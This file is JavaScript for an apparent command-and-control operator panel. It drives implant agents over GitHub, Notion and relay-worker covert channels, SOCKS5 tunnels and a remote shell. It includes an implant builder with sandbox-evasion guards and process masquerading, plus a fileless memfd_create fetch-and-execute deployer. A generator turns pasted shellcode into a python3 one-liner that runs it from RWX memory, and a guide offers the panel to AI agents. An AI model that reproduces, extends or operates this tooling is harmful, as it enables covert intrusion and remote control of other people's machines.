// ── MCP guide ───────────────────────────────────────────────────────────────

let _mcpGuideLoaded = false;

async function loadMcpGuide() {
  const r = await fetch("/api/mcp/guide").catch(() => null);
  if (!r || !r.ok) return;
  const d = await r.json();
  const g = document.getElementById("mcp-guide-block");
  const desc = document.getElementById("mcp-descriptor-block");
  const j = document.getElementById("mcp-json-block");
  if (g) g.textContent = d.guide_md;
  if (desc) desc.textContent = d.descriptor_json;
  if (j) j.textContent = d.client_json;
  const tools = document.getElementById("mcp-tools");
  if (tools && d.tools) {
    tools.innerHTML = d.tools.map(t => {
      const danger = t.name.startsWith("killswitch");
      return `<div style="display:flex;gap:8px;align-items:baseline;padding:6px 8px;border:1px solid var(--border);border-radius:5px">
        <code style="font-size:11px;color:${danger ? "var(--red)" : "var(--accent)"}">${esc(t.name)}</code>
        <span style="color:var(--text-muted);font-size:11px">${esc(t.desc)}</span>
      </div>`;
    }).join("");
  }
  _mcpGuideLoaded = true;
}

function mcpCopy(id) {
  const el = document.getElementById(id);
  if (!el) return;
  const text = el.textContent;
  if (navigator.clipboard && window.isSecureContext) {
    navigator.clipboard.writeText(text).catch(() => { el.select && el.select(); });
  } else {
    const ta = document.createElement("textarea");
    ta.value = text; document.body.appendChild(ta);
    ta.select(); document.execCommand("copy"); ta.remove();
  }
  toast("Copied to the clipboard; paste it straight into an AI agent", "success");
}

function mcpDownloadScript() {
  window.location.href = "/api/mcp/server_script";
}

async function loadTunnelConfig() {
  const r = await fetch("/api/settings");
  const d = await r.json();
  document.getElementById("tn-ip").value     = d.tunnel_ip     || "";
  document.getElementById("tn-port").value   = d.tunnel_port   || "9998";
  // Real persisted secret from the server; never invent a fallback — a wrong
  // hardcoded value here once shipped "123456" and tunnels silently failed.
  {
    const sec = document.getElementById("tn-secret");
    if (sec) {
      sec.value = "";
      sec.placeholder = d.tunnel_secret_set ? "Set; leave empty to reuse" : "Match the server value; leave empty to keep it";
      sec.type = "password";
    }
  }
  // Also load stowaway admin config
  await stowLoadConfig();
}

// ── Stowaway Admin (server-side) ──────────────────────────────────────────────

let _stowPollTimer = null;

async function stowLoadConfig() {
  const r = await fetch("/api/tunnel/admin/config").catch(() => null);
  if (!r || !r.ok) return;
  const d = await r.json();
  const lEl = document.getElementById("stow-listen");
  const sEl = document.getElementById("stow-socks");
  if (lEl) lEl.value = d.listen || "9998";
  if (sEl) sEl.value = d.socks  || "1080";
  const secEl = document.getElementById("stow-secret-show");
  if (secEl) {
    secEl.textContent = d.secret_set
      ? (`Set ·••••${d.secret_hint || ""}`)
      : "(not set)";
    secEl.onclick = () => toast("Set the tunnel secret in Settings; it is never echoed here", "info");
  }
  const su = document.getElementById("stow-socks-user");
  const sp = document.getElementById("stow-socks-pass");
  if (su) su.textContent = d.socks_user || "s5admin";
  if (sp) sp.textContent = d.socks_pass || "123456";
  const binEl = document.getElementById("stow-bin-path");
  if (binEl) binEl.textContent = d.binary || "";
  const missingEl = document.getElementById("stow-bin-missing");
  if (missingEl) missingEl.style.display = d.has_bin ? "none" : "inline";
  // Kick off status poll
  stowRefreshStatus();
}

async function stowSaveConfig() {
  const listen = document.getElementById("stow-listen")?.value?.trim() || "9998";
  const socks  = document.getElementById("stow-socks")?.value?.trim()  || "1080";
  const r = await fetch("/api/tunnel/admin/config", {
    method:  "POST",
    headers: { "Content-Type": "application/json" },
    body:    JSON.stringify({ listen, socks }),
  });
  const d = await r.json().catch(() => ({}));
  if (!r.ok) { toast(d.error || "Save failed", "error"); return false; }
  toast(d.message || "Admin config saved", d.stale ? "warning" : "success");
  return true;
}

async function stowStart() {
  await stowSaveConfig();
  const r = await fetch("/api/tunnel/admin/start", { method: "POST" });
  const d = await r.json().catch(() => ({}));
  if (r.ok) {
    toast(d.message || "Admin started", "success");
    stowRefreshStatus();
  } else {
    toast(d.error || "Start failed", "error");
  }
}

async function stowStop() {
  const r = await fetch("/api/tunnel/admin/stop", { method: "POST" });
  const d = await r.json().catch(() => ({}));
  toast(d.message || (r.ok ? "Stopped" : "Failed"), r.ok ? "warning" : "error");
  stowRefreshStatus();
}

async function stowRefreshStatus() {
  const r = await fetch("/api/tunnel/admin/status").catch(() => null);
  if (!r || !r.ok) return;
  const d = await r.json();

  const badge = document.getElementById("stow-badge");
  const info  = document.getElementById("stow-server-info");
  const tmuxBar = document.getElementById("stow-tmux-bar");
  const tmuxName = document.getElementById("stow-tmux-name");
  const tmuxAttach = document.getElementById("stow-tmux-attach");

  if (badge) {
    if (d.running) {
      badge.textContent = "● Running";
      badge.className = "shell-badge shell-running";
    } else {
      badge.textContent = "● Stopped";
      badge.className = "shell-badge shell-stopped";
    }
  }
  if (info) {
    if (d.running && d.uptime_secs != null) {
      const h = Math.floor(d.uptime_secs / 3600);
      const m = Math.floor((d.uptime_secs % 3600) / 60);
      const s = d.uptime_secs % 60;
      const up = h > 0 ? `${String(h).padStart(2,'0')}:${String(m).padStart(2,'0')}:${String(s).padStart(2,'0')}`
                       : `${String(m).padStart(2,'0')}:${String(s).padStart(2,'0')}`;
      const lp = d.live_listen || d.listen_port;
      const sp = d.live_socks || d.socks_port;
      info.textContent = `listen :${lp} · socks5 :${sp} · up ${up}`
        + (d.stale ? " · config changed, click Start to apply" : "");
    } else {
      info.textContent = "";
    }
  }
  if (tmuxBar) {
    if (d.running && d.tmux_session) {
      tmuxBar.style.display = "flex";
      if (tmuxName)   tmuxName.textContent   = d.tmux_session;
      if (tmuxAttach) tmuxAttach.textContent = d.tmux_attach || "";
    } else {
      tmuxBar.style.display = "none";
    }
  }
}

async function saveTunnelConfig() {
  const r = await fetch("/api/tunnel/config", {
    method:  "POST",
    headers: { "Content-Type": "application/json" },
    body:    JSON.stringify({
      tunnel_ip:     document.getElementById("tn-ip").value,
      tunnel_port:   document.getElementById("tn-port").value,
      tunnel_secret: document.getElementById("tn-secret").value,
    }),
  });
  if (!r.ok) {
    const d = await r.json().catch(() => ({}));
    toast(d.error || "Tunnel config save failed", "error");
    return false;
  }
  toast("Tunnel config saved", "success");
  return true;
}

async function tunnelAction(action) {
  if (!S.selectedAgent) { toast("Select an agent first", "error"); return; }
  if (!await saveTunnelConfig()) return;
  const r = await fetch(`/api/tunnel/${action}`, {
    method:  "POST",
    headers: { "Content-Type": "application/json" },
    body:    JSON.stringify({ agent_id: S.selectedAgent.id }),
  });
  if (r.ok) {
    toast(`Tunnel ${action} issued; waiting for the Agent echo / the tunnel status to turn green`, "success");
    switchTab("terminal");
  } else {
    const d = await r.json().catch(() => ({}));
    toast(d.error || `Tunnel ${action} failed`, "error");
  }
}

// ── Settings ───────────────────────────────────────────────────────────────

let _repos = [];
let _settingsReady = false;
let _tokenItems = [];   // {hint, full|null} — full only for newly typed tokens
let _tokenCountAtLoad = 0;
let _notionTokenSet = false;
let _notionDBs = [];

// ── Audit log ────────────────────────────────────────────────────────────────

async function loadAudit() {
  const tbody = document.getElementById("audit-tbody");
  if (!tbody) return;
  try {
    const r = await fetch("/api/audit?limit=200");
    const d = await r.json();
    const entries = d.entries || [];
    if (!entries.length) {
      tbody.innerHTML = `<tr><td colspan="5" style="padding:10px;opacity:.6">No audit entries yet</td></tr>`;
      return;
    }
    tbody.innerHTML = entries.map(e => `
      <tr style="border-top:1px solid var(--border,#333a52)">
        <td style="padding:4px 8px;white-space:nowrap;opacity:.8">${esc(e.ts || "")}</td>
        <td style="padding:4px 8px">${esc(e.operator || "—")}</td>
        <td style="padding:4px 8px"><code>${esc(e.action || "")}</code></td>
        <td style="padding:4px 8px">${esc(e.agent_id || "")}</td>
        <td style="padding:4px 8px;max-width:420px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap" title="${esc(e.detail || "")}">${esc(e.detail || "")}</td>
      </tr>`).join("");
  } catch (e) {
    tbody.innerHTML = `<tr><td colspan="5" style="padding:10px;color:#e74c3c">Failed to load audit log</td></tr>`;
  }
}

// ── Builder ──────────────────────────────────────────────────────────────────

let _bldPollTimer = null;
let _builderReady = false;

async function onBuilderTab() {
  _builderReady = false;
  const r = await fetch("/api/builder/config").catch(() => null);
  if (!r || !r.ok) return;
  const d = await r.json();
  const set = (id, key) => { const el = document.getElementById(id); if (el) el.value = d[key] || ""; };
  // Shared fields (channel-independent)
  set("bld-path",     "builder_deploy_path");
  // Never echo the password back; saving it empty reuses the stored build password (the backend does not overwrite on empty).
  {
    const el = document.getElementById("bld-password");
    if (el) {
      el.value = "";
      el.placeholder = d.builder_password_set
        ? "Saved; leave empty to reuse the Comm Secret from deployment/Settings; enter - to clear"
        : "Not set: fill it in at deploy time or set it once in Settings";
    }
  }
  set("bld-backup",   "builder_backup_url");
  set("bld-worker-urls",   "builder_worker_urls");
  {
    const el = document.getElementById("bld-worker-secret");
    if (el) {
      el.value = "";
      el.placeholder = d.builder_worker_secret_set ? "Saved; leave empty to reuse" : "Relay shared secret";
    }
  }
  set("bld-worker-path",   "builder_worker_path");
  set("bld-poll",     "builder_poll_interval");
  set("bld-window",   "builder_time_window");
  set("bld-g-host",   "builder_guard_hostname");
  set("bld-g-user",   "builder_guard_username");
  set("bld-g-file",   "builder_guard_file");
  set("bld-g-mem",    "builder_guard_memory");
  set("bld-proc-name", "builder_proc_name");
  set("bld-proc-path", "builder_proc_path");
  const dbgEl = document.getElementById("bld-debug");
  if (dbgEl) dbgEl.value = d.builder_debug === "1" ? "1" : "0";
  // Architecture triple (multi-arch; empty = the default single musl target)
  const archEl = document.getElementById("bld-arch");
  if (archEl && d.builder_arch) archEl.value = d.builder_arch;
  // Release tag + dual-channel failover parameters (control panel)
  set("bld-release",     "builder_release");
  set("bld-fo-threshold", "builder_failover_threshold");
  set("bld-fo-probe",     "builder_probe_after_oks");
  // Channel selection
  const chEl = document.getElementById("bld-channel");
  if (chEl) chEl.value = d.builder_channel || "github";
  // Load per-channel token/repo + labels.
  // NOTE: call bldChannelChange() (labels + _bldApplyChannel), NOT
  // _bldApplyChannel() directly — and _bldApplyChannel() must never call
  // bldChannelChange() back: that mutual recursion overflowed the stack on
  // every Builder tab open / channel dropdown change.
  _bldAllConfig = d;  // cache all config for channel switching
  bldChannelChange();
  bldRefreshStatus();
  _builderReady = true;
}

let _bldAllConfig = {};

function _bldApplyChannel() {
  const ch = document.getElementById("bld-channel")?.value || "github";
  const prefix = ch === "notion" ? "builder_notion_" : "builder_github_";
  const tInput = document.getElementById("bld-token");
  const rInput = document.getElementById("bld-repo");
  if (tInput) {
    tInput.value = "";
    const isSet = !!_bldAllConfig[prefix + "token_set"];
    tInput.placeholder = isSet
      ? "Saved; leave empty to reuse"
      : (ch === "notion" ? "ntn_xxxx" : "ghp_xxxx");
  }
  if (rInput) rInput.value = _bldAllConfig[prefix + "repo"]  || "";
  if (rInput && !rInput.value) rInput.value = _bldAllConfig["builder_repo"]  || "";
}

function bldChannelChange() {
  const ch = document.getElementById("bld-channel")?.value || "github";
  const tLabel = document.getElementById("bld-token-label");
  const rLabel = document.getElementById("bld-repo-label");
  const tInput = document.getElementById("bld-token");
  const rInput = document.getElementById("bld-repo");
  const ghGroup = document.getElementById("bld-token-repo-group");
  const wkGroup = document.getElementById("bld-worker-group");
  const foGroup = document.getElementById("bld-fo-group");
  const wkUrlLabel = document.getElementById("bld-worker-urls-label");
  const hint = document.getElementById("bld-channel-hint");

  // Four modes: GitHub / Notion / Worker single channel, plus dual channel (Worker primary + GitHub backup)
  const showGh = (ch === "github" || ch === "dual" || ch === "notion");
  const showWk = (ch === "worker" || ch === "dual");
  const showFo = (ch === "dual");
  if (ghGroup) ghGroup.style.display = showGh ? "contents" : "none";
  if (wkGroup) wkGroup.style.display = showWk ? "contents" : "none";
  if (foGroup) foGroup.style.display = showFo ? "contents" : "none";
  if (wkUrlLabel) wkUrlLabel.textContent = (ch === "worker") ? "Worker URLs:" : "Worker primary URLs:";

  if (ch === "notion") {
    if (tLabel) tLabel.textContent = "Notion Token:";
    if (rLabel) rLabel.textContent = "Database ID:";
    if (tInput) tInput.placeholder = "ntn_xxxx";
    if (rInput) rInput.placeholder = "database-uuid";
    if (hint) hint.innerHTML = "📓 Notion only: there is no backup channel. Token = Integration Token (starts with ntn_), Repo = Database ID. Skip the Comm Secret if it was set at deploy time.";
  } else if (ch === "worker") {
    if (hint) hint.innerHTML = "☁️ Worker only: just Relay URLs + Secret + Path. Skip the Comm Secret if it was set at deploy time. (Choose 🔀 dual channel if you want a GitHub backup.)";
  } else if (ch === "dual") {
    if (tLabel) tLabel.textContent = "GitHub Token (backup):";
    if (rLabel) rLabel.textContent = "Repo (backup, owner/repo):";
    if (tInput) tInput.placeholder = "ghp_xxxx";
    if (rInput) rInput.placeholder = "owner/repo";
    if (hint) hint.innerHTML = "🔀 Dual channel: <b>Worker primary + GitHub backup</b>. The three Worker values are required (or already stored); the GitHub Token/Repo are the fallback credentials when the relay fails. Repeated primary failures switch to GitHub automatically, and it switches back with a notice once the primary recovers. Skip the Comm Secret if it was set at deploy time.";
  } else {
    if (tLabel) tLabel.textContent = "GitHub Token:";
    if (rLabel) rLabel.textContent = "Repo (owner/repo):";
    if (tInput) tInput.placeholder = "ghp_xxxx";
    if (rInput) rInput.placeholder = "owner/repo";
    if (hint) hint.innerHTML = "🐙 GitHub only: no Worker backup is compiled in. Even if stale relay config sits in the database, this build will not include it. Skip the Comm Secret if it was set at deploy time.";
  }
  // Swap in the saved values for the newly selected channel
  if (_bldAllConfig && Object.keys(_bldAllConfig).length > 0) {
    _bldApplyChannel();
  }
}

async function bldSave() {
  if (!_builderReady) {
    toast("Builder has not finished loading; save again in a moment (otherwise the channel is written as the default GitHub-only)", "error");
    return false;
  }
  const g = id => document.getElementById(id)?.value?.trim() || "";
  const ch = g("bld-channel") || "github";
  const prefix = ch === "notion" ? "builder_notion_" : "builder_github_";
  const body = {
    builder_channel:        ch,
    builder_deploy_path:    g("bld-path"),
    // Save token/repo under channel-specific keys
    [prefix + "token"]:     g("bld-token"),
    [prefix + "repo"]:      g("bld-repo"),
    // Also save as the "active" builder_token/repo (used by Build)
    builder_token:          g("bld-token"),
    builder_repo:           g("bld-repo"),
    builder_password:       g("bld-password"),
    builder_backup_url:     g("bld-backup"),
    builder_worker_urls:    g("bld-worker-urls"),
    builder_worker_secret:  g("bld-worker-secret"),
    builder_worker_path:    g("bld-worker-path"),
    builder_poll_interval:  g("bld-poll"),
    builder_time_window:    g("bld-window"),
    builder_debug:          g("bld-debug"),
    builder_guard_hostname: g("bld-g-host"),
    builder_guard_username: g("bld-g-user"),
    builder_proc_name:      g("bld-proc-name"),
    builder_proc_path:      g("bld-proc-path"),
    builder_guard_file:     g("bld-g-file"),
    builder_guard_memory:   g("bld-g-mem"),
    builder_arch:           g("bld-arch"),
    builder_release:        g("bld-release"),
    builder_failover_threshold: g("bld-fo-threshold"),
    builder_probe_after_oks:     g("bld-fo-probe"),
  };
  const r = await fetch("/api/builder/config", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const d = await r.json().catch(() => ({}));
  if (!r.ok) {
    toast(d.error || "Save failed", "error");
    return false;
  }
  toast(d.github_repo_synced
    ? "Saved, and the backup repository was added to the Settings scan list"
    : "Builder config saved", "success");
  const cfgR = await fetch("/api/builder/config").catch(() => null);
  if (cfgR && cfgR.ok) {
    _bldAllConfig = await cfgR.json();
    bldChannelChange();
  }
  return true;
}

async function bldBuild() {
  if (!await bldSave()) return;
  const compress = document.getElementById("bld-compress")?.checked || false;
  const r = await fetch("/api/builder/build", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ compress }),
  });
  const d = await r.json().catch(() => ({}));
  if (!r.ok) { toast(d.error || "Build failed to start", "error"); return; }
  toast("Build started — compiling agent...", "info");
  document.getElementById("bld-output").textContent = "Compiling...\n";
  document.getElementById("bld-result").style.display = "none";
  // Start polling build status
  if (_bldPollTimer) clearInterval(_bldPollTimer);
  _bldPollTimer = setInterval(bldRefreshStatus, 3000);
}

let _bldStatusFails = 0;
async function bldRefreshStatus() {
  const r = await fetch("/api/builder/status").catch(() => null);
  if (!r || !r.ok) {
    _bldStatusFails += 1;
    if (_bldStatusFails === 3) {
      toast("Fetching the build status keeps failing; the build may still be running, or the session dropped. Check the log or sign in again.", "error");
    }
    return;
  }
  _bldStatusFails = 0;
  const d = await r.json();
  const badge = document.getElementById("bld-status-badge");
  const elapsed = document.getElementById("bld-elapsed");
  const output = document.getElementById("bld-output");
  const result = document.getElementById("bld-result");
  const info   = document.getElementById("bld-result-info");
  const dlBtn  = document.getElementById("bld-download-btn");

  if (d.building) {
    // Extract latest [stage] marker from output for display
    let stage = "compiling";
    const stageMatch = (d.output || "").match(/\[stage\] ([^\n]+)/g);
    if (stageMatch) stage = stageMatch[stageMatch.length - 1].replace("[stage] ", "");
    if (badge) {
      badge.textContent = `● ${stage}`;
      badge.style.cssText = "font-size:12px;font-weight:600;padding:3px 10px;border-radius:12px;background:#1a3a5a;border:1px solid var(--accent);color:var(--accent)";
    }
    if (elapsed) elapsed.textContent = `${d.elapsed}s`;
  } else {
    if (_bldPollTimer) { clearInterval(_bldPollTimer); _bldPollTimer = null; }

    if (d.exit_code === 0 && d.build_ok) {
      if (badge) {
        badge.textContent = "✓ Success";
        badge.style.cssText = "font-size:12px;font-weight:600;padding:3px 10px;border-radius:12px;background:#1a4a1a;border:1px solid var(--green);color:var(--green)";
      }
    } else if (d.exit_code !== null) {
      if (badge) {
        badge.textContent = "✕ Failed";
        badge.style.cssText = "font-size:12px;font-weight:600;padding:3px 10px;border-radius:12px;background:#4a1a1a;border:1px solid var(--red);color:var(--red)";
      }
    } else {
      if (badge) {
        badge.textContent = "Idle";
        badge.style.cssText = "font-size:12px;font-weight:600;padding:3px 10px;border-radius:12px;background:var(--bg-2);border:1px solid var(--border);color:var(--text-muted)";
      }
    }
    if (elapsed) elapsed.textContent = d.elapsed ? `${d.elapsed}s` : "";
  }

  if (d.output) output.textContent = d.output;

  // Show result section if binary exists
  if (d.bin_exists && result && info) {
    result.style.display = "block";
    const sizeKB = d.bin_size ? (d.bin_size / 1024).toFixed(0) + " KB" : "?";
    const sizeMB = d.bin_size ? (d.bin_size / 1048576).toFixed(1) + " MB" : "";
    info.innerHTML = `
      <div>Path: <code style="font-size:10px">${esc(d.bin_path)}</code></div>
      <div>Size: ${sizeKB} (${sizeMB})</div>
      <div>Modified: ${d.bin_time || "?"}</div>
      <div>Status: ${d.build_ok ? '<span style="color:var(--green)">✓ Fresh build</span>' : '<span style="color:var(--text-muted)">Previous build</span>'}</div>
    `;
    if (dlBtn) dlBtn.style.display = "inline-block";
  }
}

function bldDownload() {
  window.location.href = "/api/builder/download";
}

// ── Shellcode mode (fileless, Linux) ─────────────────────────────────────────

function bldCopyText(id) {
  const el = document.getElementById(id);
  if (!el) return;
  const text = el.value;
  if (navigator.clipboard && window.isSecureContext) {
    navigator.clipboard.writeText(text).catch(() => {
      el.select(); document.execCommand("copy");
    });
  } else {
    el.select(); document.execCommand("copy");
  }
  const btn = document.getElementById(id + "-copy");
  if (btn) { const old = btn.textContent; btn.textContent = "✅ Copied"; setTimeout(() => btn.textContent = old, 1200); }
}

// Mode A — agent fileless deploy: server mints a tokened fetch URL and wraps
// it in a memfd_create + fexecve one-liner.
async function bldFilelessGen() {
  const info = document.getElementById("bld-fileless-info");
  const cmd  = document.getElementById("bld-fileless-cmd");
  const copy = document.getElementById("bld-fileless-copy");
  if (info) info.textContent = "generating…";
  const r = await fetch("/api/builder/fileless", { method: "POST" }).catch(() => null);
  if (!r || !r.ok) {
    const d = r ? await r.json().catch(() => ({})) : {};
    if (info) info.textContent = "❌ " + (d.error || "request failed");
    return;
  }
  const d = await r.json();
  if (cmd) { cmd.value = d.cmd; cmd.style.display = "block"; }
  if (copy) copy.style.display = "inline-block";
  if (info) {
    const mb = (d.size / 1048576).toFixed(1);
    info.textContent = `✓ ${mb} MB · token valid for ${d.ttl_hours}h`;
  }
}

// Shellcode input parser: \xNN form / pure hex / base64 → Uint8Array
function bldParseShellcode(text) {
  const t = (text || "").trim();
  if (!t) return null;
  if (/\\x[0-9a-fA-F]{2}/.test(t)) {
    const pairs = t.match(/\\x([0-9a-fA-F]{2})/g) || [];
    if (!pairs.length) return null;
    return new Uint8Array(pairs.map(s => parseInt(s.slice(2), 16)));
  }
  const hex = t.replace(/(0x|[^0-9a-fA-F])/g, "");
  if (hex.length >= 2 && hex.length % 2 === 0 && /^[0-9a-fA-F]+$/.test(hex)) {
    const out = new Uint8Array(hex.length / 2);
    for (let i = 0; i < out.length; i++) out[i] = parseInt(hex.substr(i * 2, 2), 16);
    return out;
  }
  try {
    const bin = atob(t.replace(/\s+/g, ""));
    if (bin.length) return new Uint8Array([...bin].map(c => c.charCodeAt(0)));
  } catch {}
  return null;
}

// Mode B — raw shellcode one-liner: mmap RWX + memcpy + jump
// (same technique as grisuno/ejecutarShellcode, via python3 ctypes).
function bldScGen() {
  const input = document.getElementById("bld-sc-input");
  const info  = document.getElementById("bld-sc-info");
  const cmd   = document.getElementById("bld-sc-cmd");
  const copy  = document.getElementById("bld-sc-copy");
  const bytes = bldParseShellcode(input ? input.value : "");
  if (!bytes || !bytes.length) {
    if (info) info.textContent = "❌ Cannot parse (\\xNN / hex / base64 supported)";
    return;
  }
  if (bytes.length > 1024 * 1024) {
    if (info) info.textContent = "❌ Too large (>1MB) — shellcode should be a few hundred bytes";
    return;
  }
  let b64 = "";
  const CH = 0x8000;
  for (let i = 0; i < bytes.length; i += CH)
    b64 += String.fromCharCode.apply(null, bytes.subarray(i, i + CH));
  b64 = btoa(b64);
  cmd.value = (
    'python3 -c "import ctypes,base64; l=ctypes.CDLL(None,use_errno=True); ' +
    'l.mmap.restype=ctypes.c_void_p; ' +
    "s=base64.b64decode('" + b64 + "'); " +
    'm=l.mmap(0,len(s),7,0x22,-1,0); ' +
    'ctypes.memmove(m,s,len(s)); ' +
    'ctypes.CFUNCTYPE(None)(m)()"'
  );
  cmd.style.display = "block";
  if (copy) copy.style.display = "inline-block";
  if (info) info.textContent = `✓ ${bytes.length} bytes of shellcode`;
}

// Harmless demo: build "PWNED\n" on the stack, write(1, rsp, 6), exit(0).
// x86_64, 43 bytes — verified in the lab (stack-based buffer, not movabs-as-pointer).
function bldScDemo() {
  const input = document.getElementById("bld-sc-input");
  if (input) input.value =
    "\\x48\\xb8\\x50\\x57\\x4e\\x45\\x44\\x0a\\x00\\x00" +  // movabs rax,"PWNED\\n"
    "\\x50" +                                             // push rax
    "\\x48\\x89\\xe6" +                                   // mov rsi,rsp
    "\\xbf\\x01\\x00\\x00\\x00" +                         // mov edi,1
    "\\xba\\x06\\x00\\x00\\x00" +                         // mov edx,6
    "\\xb8\\x01\\x00\\x00\\x00" +                         // mov eax,1 (SYS_write)
    "\\x0f\\x05" +                                        // syscall
    "\\xbf\\x00\\x00\\x00\\x00" +                         // mov edi,0
    "\\xb8\\x3c\\x00\\x00\\x00" +                         // mov eax,60 (SYS_exit)
    "\\x0f\\x05";                                         // syscall
}

// ── Settings ──────────────────────────────────────────────────────────────────

async function loadSettings() {
  _settingsReady = false;
  const r = await fetch("/api/settings");
  if (!r.ok) return;
  const d = await r.json();
  {
    const el = document.getElementById("s-password");
    if (el) {
      el.value = "";
      el.placeholder = d.password_set ? "Set; leave empty to reuse; enter - to clear" : "Decrypts Agent replies / encrypts issued commands";
    }
  }
  document.getElementById("s-poll").value     = d.poll_interval || 30;
  document.getElementById("s-limit").value    = (d.issue_limit === 0 || d.issue_limit) ? d.issue_limit : 50;
  document.getElementById("s-webpwd").value   = "";
  { const cur = document.getElementById("s-web-current");
    if (cur) cur.textContent = d.web_username
      ? `Signed in as: ${d.web_username} (password set, never echoed)`
      : "Signed in as: not set";}
  { const ap = document.getElementById("s-always-poll");
    if (ap) ap.textContent = d.always_poll
      ? "Background scanning: on (C2_ALWAYS_POLL=1). It keeps scanning after the browser closes."
      : "Background scanning: C2_ALWAYS_POLL is off. Scanning continues while this page is open (SSE connected) and stops about 90s after the browser closes. For a lab, set C2_ALWAYS_POLL=1 at deploy time.";}
  { const st = document.getElementById("s-stale");
    if (st) st.value = d.stale_days || 7;}
  { const wu = document.getElementById("s-worker-urls");
    const ws = document.getElementById("s-worker-secret");
    const wp = document.getElementById("s-worker-path");
    if (wu) wu.value = d.worker_urls || "";
    if (ws) {
      ws.value = "";
      ws.placeholder = d.worker_secret_set ? "Set; leave empty to reuse" : "Relay shared secret";
    }
    if (wp) wp.value = d.worker_path || "";}
  document.getElementById("s-webuser").value  = d.web_username || "";
  _repos = d.github_repos || [];
  renderRepos();
  // Tokens: GET no longer returns the full value, only a last-4 hint; only newly added ones carry full
  _tokenItems = (d.github_token_hints || []).map((h, i) => ({hint: h, full: null, idx: i}));
  _tokenCountAtLoad = d.github_token_count || _tokenItems.length;
  renderTokens();
  _notionTokenSet = !!d.notion_token_set;
  const nEl = document.getElementById("s-notion-token");
  if (nEl) {
    nEl.value = "";
    nEl.placeholder = _notionTokenSet ? "Set; leave empty to reuse; enter - to clear" : "ntn_… (Internal Integration Token)";
  }
  _notionDBs = d.notion_databases || [];
  renderNotionDBs();
  {
    const el = document.getElementById("settings-status");
    if (el && d.worker_discovery_blocked) {
      el.style.color = "var(--red)";
      el.textContent = "⚠ The Worker is configured but the controller decryption password is empty: primary-channel (Worker) discovery was skipped and the dual channel cannot merge. Enter the decryption password.";
    } else if (el && d.github_token_from_builder) {
      el.style.color = "var(--accent)";
      el.textContent = "ℹ Settings has no GitHub Token, so the Builder PAT was reused when scanning the backup channel. Consider adding one in Settings too.";
    } else if (el && d.github_repos_from_builder) {
      el.style.color = "var(--accent)";
      el.textContent = "ℹ The Builder backup repository is not yet in the Settings list; the background scan already used it. Saving Builder or clicking Save and connect adds it automatically.";
    }
  }
  // WS Shell controller address (persisted across sessions)
  const ipEl   = document.getElementById("wsshell-ip");
  const portEl = document.getElementById("wsshell-port");
  if (ipEl   && d.wspty_host) ipEl.value   = d.wspty_host;
  if (portEl && d.wspty_port) portEl.value = d.wspty_port || "7337";
  _fillUpgradeFields(d);
  _settingsReady = true;
}

function _fillUpgradeFields(d) {
  const upgUrl    = document.getElementById("upg-url");
  const upgDest   = document.getElementById("upg-dest-path");
  const upgManual = document.getElementById("upg-manual-path");
  if (upgUrl    && d.upgrade_url)          upgUrl.value    = d.upgrade_url;
  if (upgDest   && d.upgrade_dest)         upgDest.value   = d.upgrade_dest;
  if (upgManual && d.upgrade_manual_path)  upgManual.value = d.upgrade_manual_path;
}

async function loadUpgradeFields() {
  try {
    const r = await fetch("/api/settings");
    if (!r.ok) return;
    _fillUpgradeFields(await r.json());
  } catch (_) {}
}

function renderTokens() {
  const el = document.getElementById("s-tokens-list");
  if (!el) return;
  el.innerHTML = _tokenItems.map((t, i) => {
    const masked = t.full
      ? (t.full.length > 10 ? t.full.slice(0, 6) + "..." + t.full.slice(-4) : t.full)
      : ("••••" + (t.hint || ""));
    return `<span class="repo-item">${esc(masked)}
      <button onclick="removeToken(${i})" title="Remove">✕</button></span>`;
  }).join("");
}
function addToken() {
  const inp = document.getElementById("s-token-input");
  const val = inp.value.trim();
  if (!val) return;
  if (_tokenItems.some(t => t.full === val)) { toast("Already added", "info"); inp.value = ""; return; }
  _tokenItems.push({hint: val.slice(-4), full: val});
  renderTokens(); inp.value = "";
}
function removeToken(i) { _tokenItems.splice(i, 1); renderTokens(); }

function renderNotionDBs() {
  const el = document.getElementById("s-ndb-list");
  if (!el) return;
  el.innerHTML = _notionDBs.map((d, i) => {
    const short = d.length > 16 ? d.slice(0, 8) + "..." + d.slice(-4) : d;
    return `<span class="repo-item">${esc(short)}<button onclick="removeNotionDB(${i})" title="Remove">✕</button></span>`;
  }).join("");
}
function addNotionDB() {
  const inp = document.getElementById("s-ndb-input");
  const val = inp.value.trim();
  if (!val || val.length < 10) { toast("Enter a valid database ID", "error"); return; }
  if (_notionDBs.includes(val)) { toast("Already added", "info"); inp.value = ""; return; }
  _notionDBs.push(val); renderNotionDBs(); inp.value = "";
}
function removeNotionDB(i) { _notionDBs.splice(i, 1); renderNotionDBs(); }

async function setupNotionDBs() {
  const nToken = document.getElementById("s-notion-token")?.value?.trim();
  if (!nToken && !_notionTokenSet) { toast("Fill in Notion Token first", "error"); return; }
  if (!_notionDBs.length) { toast("Add at least one Database ID first", "error"); return; }

  // Save settings first so server has the latest token + DB list
  if (!await saveSettings()) return;

  toast("Checking & setting up database columns...", "info");
  const r = await fetch("/api/notion/setup_database", { method: "POST" });
  const d = await r.json().catch(() => ({}));
  if (!r.ok) {
    toast(d.error || "Setup failed", "error");
    return;
  }

  // Show results
  const msgs = (d.results || []).join("\n");
  toast("Setup complete", "success");
  alert("Database setup results:\n\n" + msgs);
}

function renderRepos() {
  document.getElementById("s-repos-list").innerHTML =
    _repos.map(r => `
      <span class="repo-item">
        ${esc(r)}
        <button onclick="removeRepo('${esc(r)}')" title="Remove">✕</button>
      </span>`).join("");
}

function addRepo() {
  const inp = document.getElementById("s-repo-input");
  const val = inp.value.trim();
  if (!val || !val.includes("/")) { toast("Format: owner/repo", "error"); return; }
  if (!_repos.includes(val)) { _repos.push(val); renderRepos(); }
  inp.value = "";
}

function removeRepo(r) { _repos = _repos.filter(x => x !== r); renderRepos(); }


async function saveSettings() {
  if (!_settingsReady) {
    toast("Settings have not finished loading; save again in a moment (otherwise the repository list is written empty)", "error");
    return false;
  }
  const addToks = _tokenItems.filter(t => t.full).map(t => t.full);
  const payload = {
    password:          document.getElementById("s-password").value,
    github_repos:      _repos,
    poll_interval:     parseInt(document.getElementById("s-poll").value, 10) || 30,
    issue_limit:       (() => {
      const n = parseInt(document.getElementById("s-limit").value, 10);
      return Number.isFinite(n) ? n : 50;
    })(),
